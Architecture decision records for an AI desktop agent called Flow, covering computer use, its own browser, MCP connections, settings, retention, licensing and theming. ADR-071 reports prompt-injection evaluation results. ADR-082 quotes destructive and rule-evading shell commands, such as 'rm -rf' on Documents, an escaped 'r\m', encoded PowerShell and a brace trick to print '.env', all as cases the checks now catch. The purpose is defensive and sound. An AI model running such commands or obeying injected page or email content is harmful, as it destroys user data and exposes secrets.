- **Status:** Implemented (`f365f6c`; settings in `9308510`).
- **Decision:** `POST /api/v1/runtime/stop-all` (on the token-authenticated loopback router) cancels every run and
  every registered stop hook: the desktop driver, Flow's browser and MCP servers. Electron learns from
  `GET /api/v1/runtime/activity` when a run is active, and only then registers the global stop key (default
  Ctrl+Alt+Shift+S, `DesktopSettings.stop_key`). The overlay's Stop reaches the same endpoint; Esc and the using
  chip's ■ stop the task on screen.
- **Consequences:** while Flow acts in an app, the user has a way out that works in any window.

## ADR-071 — Computer use through Cua Driver, without a VM

- **Status:** Implemented behind a setting, off by default, Windows only (`cedc06b`, `c660c8c`, `b952a3d`). Bundled
  by `desktop/scripts/bundle-cua-driver.mjs`. Measured by the Work eval on a simulated desktop
  ([evals/2026-12-12-work-computer-use.md](evals/2026-12-12-work-computer-use.md)): ordinary tasks 0/8 → 5/8 after
  three fixes to the tools (`a835583`, `b92c136`, `b2b097e`); one password-field violation found and fixed
  (`203595c`); 0 violations in 30 attack runs after it, one with the model retrying the route that got through.
  Asked what a window shows, the model never looked at it until fix 4 (`162ecfc`, tool descriptions); since then the
  email injection attack reaches it (2 of 2 runs, neither acted on), while the note and Explorer attacks still do not.
  A first-step probe (2026-12-13) traced that to the Office tools offered beside the computer tools: without them
  those two tasks call a tool in 7 of 8 first replies, against 0–1; with thinking on, 30 of 32 first replies
  across the four tasks do.
  Only the newest screenshots go to the model: one below a 32k-token context window, three otherwise (B-210).
- **Context:** Cua Driver (MIT) is a Rust MCP server that reads each window's UI Automation tree and acts on elements
  by index without taking focus, so a text-only model can use it. Its own installer turns on telemetry and adds a
  scheduled task.
- **Decision:**
  - Flow runs a pinned `cua-driver.exe` itself, found through `FLOW_CUA_DRIVER` or Flow's own `bin` folder, never PATH;
    it never runs Cua's installer. One driver per process, started on the first `computer_*` call, stopped when idle
    and by the stop key, with telemetry off and only the tools Flow wraps.
  - The model sees three tools: `computer_apps`, `computer_look` and `computer_act`. Each step re-identifies the
    window's app and asks `policy.decide` (ADR-065); a stale state is refused; Flow acts only while its indicator is
    confirmed on screen (fail closed), one task at a time.
- **Consequences:** the real desktop is reachable, so the permission layer and the blocklist carry all the safety;
  tests use a fake driver only.

## ADR-072 — Flow's own browser: Edge with a Flow profile over CDP

- **Status:** Implemented (`232affa`, `d741cef`, `f0b38dd`, `b27f99e`, `66157ff`, `c1acd9d`).
- **Decision:** Flow starts `msedge.exe` with `--user-data-dir` under Flow's data folder and `--remote-debugging-port=0`,
  attaches only to the Edge it launched, through a minimal CDP client on the already-pinned `websockets` (no
  Playwright), with one tab. `browser_open` takes public http and https addresses only. Page text is spotlighted as
  data and taints the task; signing in, buying, sending and submitting ask; password fields are refused, with Take
  over.
- **Consequences:** none of the user's own sign-ins are reachable; a site that needs one asks the user to take over.

## ADR-073 — MCP is the connection layer for apps (amends ADR-066)

- **Status:** Implemented (`42a6637`, `19f7fac`, `54c3105`, `be0ee93`).
- **Decision:** an in-house MCP client (stdio, Streamable HTTP, in-process), with OAuth (discovery, PKCE, a loopback
  redirect, refresh) and tokens in the system credential store. Each tool's description and schema are pinned by hash
  when the server is checked; a change pauses its tools until reviewed. `readOnlyHint` and the like can only make a
  tool stricter; tools that send are blocked until Sending is on, and still ask. Work reaches every server through two
  fixed tools, `find_tools` and `use_tool`, so the prompt stays small and cached, and a server starts only when used.
- **Consequences:** no `mcp` SDK dependency; interop with the reference SDK is a dev-only test, not yet added.

## ADR-074 — A new task is the home: no opening page, a calm default, one ＋ and a three-tab rail

- **Status:** Implemented on `work/3.0-ui` (`41c37ce`, `6c4c619`, and the commit that adds this record).
- **Context:** the owner asked for a UI that works like Claude Cowork, and for the Work / Research / Code opening
  page to go. Cowork's current version (studied 2026-12-20 from its help pages and a first-hand review) opens on
  one message box with no mode to choose, keeps quick questions and long tasks in one Recents list, holds research,
  connectors and skills behind the box's ＋, and shows a task's progress, outputs and context in a right panel.
  Flow had an opening page with three cards, a home per mode, an inline row of composer pills, a capability strip
  over the conversation and nine contextual panel tabs.
- **Decision:**
  - No opening page and no mode home. `/`, `/work` and `/coding` open a new task (`homeRedirect`); a new task is
    the home: a greeting, the composer in the middle of the page (the same element that docks after the first
    message) and ideas under it, with "Working in" for Code. Work | Code stays as a small switch in the sidebar,
    and research is a choice under ＋, never a mode.
  - The sidebar is a short list of places (New task, Search, All tasks, Extensions), projects, one-line Recents
    with a status only when it says something (Needs you, Working), and the model at the foot. All tasks
    (`?view=tasks`) keeps the old mode home's search and bulk delete.
  - The composer has one ＋ for attaching and for every choice about the next message; a choice that is not on
    its default stays visible as a chip. Code's permission picker sits beside the model.
  - The right rail has three tabs that are always there, Steps, Outputs and In use, and Code adds Changes, Files
    and Graph. It opens by itself once per task, the first time a running task makes a plan or an output.
  - The default theme is a calm off-white (warm charcoal in dark) with Flow's indigo accent; the 3.0-beta palette
    stays selectable as "Flow classic". Settings is a centred window rather than a drawer.
  - Patterns are copied, looks are not (UX.md §11): Flow's own typefaces, colours, mark and words.
- **Consequences:** the first screen is the one where work starts, and the app has one way around it (the
  sidebar). Approvals are still Flow's modal review dialog, not inline cards; making them inline is a separate
  change. Saved panel widths are per mode now, so a width saved before this change is not reused.

## ADR-075 — Settings save one at a time, and only what was edited

- **Status:** Implemented (2026-12-23), from the file-by-file review.
- **Context:** the whole settings object is saved each time, and four places held a copy of it: an open Settings
  window, the theme switch, the web search choice and the folder picker. A save from an old copy silently undid
  whatever changed since. The case that matters is safety: an "Always allow" removed in Settings could come back,
  and one given in a task could vanish. Permissions also had a save route of their own beside it.
- **Decision:**
  - **One path in the app.** Settings has one ordered queue of saves; everything outside it goes through
    `changeSettings` (`store/app.ts`), which reads the current settings first. Both apply an edit with `rebase`
    (`lib/mergeSettings.ts`): field by field, only what was edited is written over what is there now.
  - **The server does not rely on it.** `SettingsService.save_settings` takes one save at a time and keeps
    permission changes that are newer than the copy being saved.
  - **Nothing half-typed is saved.** A field out of range is held back with its reason. A shorter history limit
    waits for Enter or leaving the field, and asks, because "30" typed one digit at a time saved 3 on the way
    and the next load deleted the rest.
- **Consequences:** no "Save" button is left in Settings. If another window saves between the app's read and its
  write, that change can still be lost, except a permission change; closing that gap needs a revision check on
  every field. After the backend restarts, permission edits made in a Settings window opened before it are ignored.

## ADR-076 — Where a model runs is decided in one place, and screenshots wait for consent

- **Status:** Implemented (2026-12-23). Closes a gap in ADR-071.
- **Context:** Settings promised that screenshots stay off a cloud model until the user agrees, and stored the
  answer in `apps.cloud_screenshots`, which nothing read. The words "On this device" came from the provider's
  name, although Ollama also runs models in its maker's cloud, through the same local address.
- **Decision:**
  - `app/llm/locality.py` gives the one answer to "does this model run on this device?". It is yes only for a
    loopback Ollama, a model without Ollama's `cloud` tag, and an `/api/show` that names no remote host.
    Anything else, a failed question included, counts as the cloud.
  - Every picture a tool took (computer use, the browser, a connected app) is checked when it is about to be
    sent, in new and in resent turns. To a cloud model without consent goes a line of text that says so and where to
    allow it. Pictures the user attached are the user's own choice and are sent.
  - It is asked for each request, not remembered, because a local name can be given to another model at any time.
  - The labels in the window use the same names (`runsInCloud` in `providers.ts`).
- **Consequences:** one short local question before a request that would carry a picture. If Ollama does not
  answer it, a local vision model gets no picture that time. Consent is one switch for every cloud provider.

## ADR-077 — Work in progress outlives the panel that shows it

- **Status:** Implemented (2026-12-23).
- **Context:** open files, canvas and report drafts and the user's shell lived in the component that drew them.
  Choosing another tab, closing the panel or opening another task unmounted it, so an edit was gone and a running
  command was ended, with nothing said.
- **Decision:**
  - Open files and every edit not saved yet live in stores outside the panels (`store/workspaceFiles.ts`,
    `store/unsavedDrafts.ts`), and the user's shells in `components/shellSessions.ts`, one per folder. The panels
    only show them.
  - Unsaved text is also written to the window's local storage, so a restart loses nothing. It is dropped when it
    is saved or discarded, when its task is deleted, and after 30 days.
  - **Never for secrets.** A file the server treats as holding secrets (`.env`, keys, credential files) is not
    stored that way; a test keeps the app's list equal to the server's. With history turned off nothing is stored,
    and what was is removed.
  - A file that changed on disk under unsaved edits offers both versions. A save never overwrites a change it has
    not shown.
  - There is no "unsaved changes" question on closing. In Electron a page that refuses to unload can leave a
    window that does not close; keeping the text is better than asking about it.
- **Consequences:** text from the user's files can sit in local storage, up to a million characters a file, beside
  the files themselves. A shell uses memory until it is ended.

## ADR-078 — The desktop app keeps its port

- **Status:** Implemented (2026-12-23).
- **Context:** the backend took a random port at each launch. A browser profile stores what a page remembers by
  address, port included, so layout, drafts, the open task and the pre-painted theme were lost at every start.
- **Decision:** the first launch picks a free port between 21000 and 29999, below the range systems hand out for
  outgoing connections, and later launches ask for the same one (`desktop/electron/port.cjs`). If it is taken, that
  launch uses another; taken twice running, the new one is kept. On Windows the backend holds its port alone, so
  no other program can listen on it beside Flow, and waits up to two seconds for a port still being released. The
  page is sent with `Cache-Control: no-cache`, because the same address would otherwise show an old page after an
  upgrade.
- **Consequences:** the port is predictable to programs on the same computer. It was never a secret: every request
  needs the launch token, which is still new each time. The first launch after this change starts from an empty
  layout once.

## ADR-079 — A pinned task outlives the history limit

- **Status:** Implemented (2026-12-23).
- **Context:** tasks not used for 90 days (Settings → Privacy & retention) are deleted for good. Pinned ones went
  with the rest, although pinning is how people say "keep this".
- **Decision:** the limit skips pinned tasks and sessions; Settings says so beside the limit and in the question a
  shorter one asks. Unpinning puts a task back under it. When a task is deleted, by the limit or by hand, what was
  kept on disk for it (attached files, full tool output) goes too.
- **Consequences:** someone who relies on the limit to clear everything has to unpin first; the setting says that.

## ADR-080 — The version before is kept when Flow writes over a document

- **Status:** Implemented (2026-12-23).
- **Context:** Code's changes can be undone from snapshots. Work's Office tools write into folders the user shared,
  where there is no snapshot, so a document Flow changed or replaced could not be brought back. UX.md §5 plans an
  undo journal that is not built.
- **Decision:** before `office_write` or `office_edit` writes over an existing file, Flow copies it to
  `previous-versions/<date>/` in its own data folder (`app/tools/office/previous.py`). If the copy cannot be made,
  the document is left alone. Copies are kept for 30 days and at most 1 GB, oldest removed first. The step's result says where the copy is.
- **Consequences:** bringing a version back is a copy by hand: there is no Undo button for Work yet. A document's
  earlier text stays in Flow's data folder for up to 30 days after it was changed or deleted.

## ADR-081 — Flow is open source under the MIT License

- **Status:** Implemented (2026-12-25). Supersedes ADR-055.
- **Context:** the owner wants anyone to be able to use, change and share Flow. The End User License Agreement forbade
  copying and changing it.
- **Decision:** `LICENSE.txt` is the standard MIT text, unmodified, "Copyright (c) 2026 Gowtham S". It stays the one
  source for every copy, and every package's metadata says `MIT`.
  - Setup has no license page: MIT asks nobody to accept it, only that its text comes along. It ships beside the app,
    and a release fails if that copy differs.
  - First-run setup asks for no acceptance. It says that Flow can act on the computer only where allowed, and how to
    stop it.
  - `SECURITY.md` says how to report a security problem privately.
- **Consequences:** anyone may also sell Flow or build closed products on it, as long as the notice stays. The old
  agreement's "Outcomes of use" and dispute sections are gone; MIT's "as is" clause replaces them. Third-party parts
  keep their own licences, so `THIRD_PARTY_NOTICES.txt` still ships. The owner's email is no longer in the app; it
  stays in Git history, in old versions of the file.

## ADR-082 — A command is judged by what it starts, and asks where that cannot be told

- **Status:** Implemented (2026-12-25).
- **Context:** the last safety check before the beta judged sample commands with the rules. Full auto would have run
  `rm -rf "$USERPROFILE/Documents"` unasked, although `$HOME` asked: the rules knew names, not what a line means. So
  did `r\m -rf`, `bash -c '…'`, encoded PowerShell, `schtasks /create` and changes to the registry. `cat .en{v..v}`
  and a commit that holds an old `.env` were printed unasked in Auto as well.
- **Decision:** `tools/code/shell_reading.py` follows a line to what it starts: through nested shells, runners such as
  `xargs`, variables set in the same line and stray backslashes. What it cannot follow is asked about, in every mode,
  where it decides what is gone to, deleted, moved, copied, written, printed or run.
  - `system_changes.py` always asks about what Windows starts, its protections, the registry, settings shared by every
    project, saved sign-ins and more rights.
  - `git_history.py` asks Git which files a command would show, within two seconds; no answer in time means a question.
  - `masking.py` takes the exact values in the project's secret files out of every command's, test's and Git's output
    before the model sees it.
- **Decision (the user's apps):** every chord with the Windows key, Ctrl+Esc, Alt+Tab and Flow's own stop key are
  refused. After an answer Flow looks at the window again and acts only on the same control in the same window. Script
  hosts are refused; Settings, the Store, launchers, file managers and wallets ask at each step. After reading a page,
  the browser asks before opening an address that carries data nobody showed it.
- **Consequences:** Full auto and Auto ask more often, for example about `rm -rf "$OUT"`. A script or test the agent
  writes and then runs is still not seen into, and encoded or older values are not masked: only Docker isolates
  commands, and the app and the guides say so.
- **Extended (2026-12-27):** a command that inline code gives to a shell in one string is read like the line's own (B-314),
  inline code asks before it touches `.git` or writes a protected file (B-315), closing programs by name asks (B-317), and
  `edit_file` never quotes a secret file (B-313).

## ADR-083 — Local models get a limit of their own, and a change of mode keeps the chat

- **Status:** Implemented (2026-12-25). Amends ADR-036, ADR-051 and ADR-062.
- **Context:** the owner found answers slow. Their 2B model ran with a 123,333-token window, because one "Context
  window" setting served cloud and local models alike. It held 6.4 GB on a computer with 16 GB and under 0.5 GB free.
- **Decision:** `local_models.context_window` (32,768 unless changed) limits models Ollama runs on this computer, in
  every request that sizes one, so none reloads it. The lowest limit wins; cloud and remote models keep the general one.
- **Decision:** a change of Ask, Plan, Edit or Auto shows at once and keeps the chat on screen (`reopenWith`). The old
  connection closes before the change is saved, a message sent meanwhile waits for the new one, and the server refuses a
  prompt whose task has other rules stored than its connection was opened with.
- **Decision:** `edit_file` takes several edits in one call by default. In the evaluation of 2026-12-12 it passed the
  same 23 of 36 tasks, with false finishes 8 against 7 of 36.
  - **Corrected 2026-12-27:** this decision counted on 16% less time and 21% fewer tokens. Both came from one task, on
    which the other configuration once used 217,023 tokens. Without that task the differences are -0.8% and +0.3%, so
    the evaluation shows no saving. The default stays: it shows no harm to the tasks solved either.
- **Decision:** smaller waits: the database connection stays open during a run (a write takes 0.5 ms instead of 7),
  Work does not wait for Docker, recall is skipped while the whole conversation is in view, and cloud connections stay
  open for two minutes. On OpenRouter each task sends a hashed `session_id`, so it stays with one provider, and Claude
  models get cache marks.
- **Decision:** cloud requests leave out a rule in `edit_file`'s parameters (`anyOf` at the top level) that Claude's
  interface refuses. Flow checks it itself.
- **Not done:** reading a new task's instructions into a local model before its first message. The websocket's setup would
  have to be shared with it first, and a copy that drifts would warm the wrong text (ADR-036).
- **Consequences:** a long task on a local model is shortened earlier than before; a larger limit is one setting away. The
  cloud parts were tested against scripted servers only.

## ADR-084 — Research is how the next message is worked on, in the same task

- **Status:** Implemented (2026-12-26). Amends ADR-063 and ADR-074; builds on ADR-083.
- **Context:** the server picks a task's loop when it connects, by the mode the task is stored with, and that was fixed
  when it was created. Turning research on in a conversation therefore started a new, empty task. The owner asked for it
  to happen in the chat they are in, both ways.
- **Decision:** `PATCH /sessions/{id}` changes a Work task's stored mode between `chat` and `research`; a Code session's
  is fixed (`mode_fixed`). The window does it as it changes Ask, Plan, Edit or Auto (`reopenWith`): it disconnects,
  saves and connects again with the chat left on screen, a message sent meanwhile waits, and the server refuses one sent
  over a connection of the other mode. Not during a run.
- **Decision:** what a past turn was stays with that turn. Usage, recovery and notifications read the mode each run had
  (its snapshot; for a private run, a note in its usage). The report, sources and research steps stay with their question.
- **Decision:** a research question is written out in full before the first stage (`research/earlier.py`), from what was
  said and answered, never from tool results, and only when it points back at something. A cloud model does it in the
  routing call; a local one gets one short call. Only the task's own model reads the chat: with another "Model for
  research workers", which may be another service, that one gets the finished question. What a model writes is used only
  while it keeps the user's words and draws on the chat, since a small one may answer or stray; else the last question
  that names a subject goes in front.
- **Decision:** a normal turn reads a Deep report whole, up to a quarter of the window. It is added for the model only.
- **Decision:** pages that research read mark the task as having read outside content (ADR-065), since the task can now
  go on with tools. An interrupted run that other turns have followed is asked again below them, with its evidence.
- **Consequences:** search queries can hold words of the chat above; with web search on Ask they are shown first. With
  history off, a switch ends what the agent remembers, as a change of permissions does, and the window says so. Only the
  newest research run shows its steps.
- **Also:** numbers beside names are gone from the sidebar, project pages, search, All tasks and the Outputs tab (the
  owner's review). Those that say what needs a look stay: changed files and problems.

## ADR-085 — A message sent while Flow writes waits below the answer until it is read

- **Status:** Implemented (2026-12-26). Amends ADR-062.
- **Context:** the server lets the model finish what it is writing and gives it the message with its next call. The window
  put the message into the transcript as soon as the server had taken it, so the rest of the answer went on below it, like
  a reply to it, and the first half kept its cursor. The owner was asked what should happen to the answer, stop or finish,
  and chose finish.
- **Decision:** the server says when the model reads such messages: `steer_read` with their number, oldest first, at the
  place where they join the history. The window holds them below the transcript, marked as waiting, and moves them in then.
  `steer_accepted` still says that the server has them. The event is sent only after that one, whatever the timing.
- **Decision:** an answer the output limit cut off is continued to its end before a waiting message is read. It was read
  by the request that continues the answer, and stood in the middle of it, in the history too.
- **Decision:** a message the run never read, because it was stopped, goes back into the box of the window it came from.
- **Consequences:** Enter does not interrupt an answer: Stop does. Alt+Enter still waits for the whole task. The golden
  traces `steering` and `steering_overflow` have the new event. A run rebuilt after a crash places the message at the
  next model call, as before.

## ADR-086 — The default colours: warm paper and warm grey

- **Status:** Implemented (2026-12-27). Amends the palette of ADR-074.
- **Context:** the owner found the dark mode too close to black and asked for the greys of claude.ai, in light as well. They
  chose its published dark over the darker grey of a picture they had sent, from both shown side by side in Flow.
- **Decision:** the "Flow" family takes the background, text and border greys published in Anthropic's design guidelines for
  apps shown inside Claude: page, sidebar and raised box are #faf9f5, #f5f4ed and #ffffff in light, #262624, #1f1e1d and
  #30302e in dark. Two steps are Flow's own, because every text must clear 4.5:1 on every surface
  (`palette-contrast.test.ts`, all families): the faintest text, and in dark the user's own bubble.
- **Decision:** only greys. The accent stays Flow's indigo, and the limits of docs/v3/UX.md §11 stand: no clay or orange,
  no typefaces, marks or words of another product.
- **Decision:** code boxes, their highlighting and diagrams follow the page's theme, in every family. The user's own shell
  stays dark, since programs choose their colours for that.
- **Consequences:** a family someone chose is not changed for them. "Flow classic" is still there; the default of
  2026-12-20, a little cooler in light and darker in dark, is not.

## ADR-087 — The title row and the sidebar are one frame

- **Status:** Implemented (2026-12-27). Amends ADR-056, which drew the title strip in the page's colour.
- **Context:** the strip was made to blend in, with no second colour and no line. It blended with the top bar under it: the
  two read as one block, darker sidebar beside it, with the task's title in both. The owner found it unprofessional.
- **Decision:** the strip takes the sidebar's colour (`--ground`). The page keeps `--surface` and draws its own edge: a line
  along its top, and beside the sidebar a rounded corner and a line down its left. With the sidebar closed, or in a narrow
  window, the line runs straight across.
- **Decision:** the strip says only "Flow". The task's title is in the top bar, and stays the window's title for the
  taskbar and Alt+Tab.
- **Rejected:** a third, darker shade for the strip. It stands out more, but three close shades on one screen read as
  stripes.
- **Consequences:** only the desktop app changes; a browser has no strip. The handle between sidebar and page lies over the
  page's line and shows itself only under the pointer, from the keyboard or while dragged. `layout.spec.ts` checks the
  frame in light and dark and in every theme family.
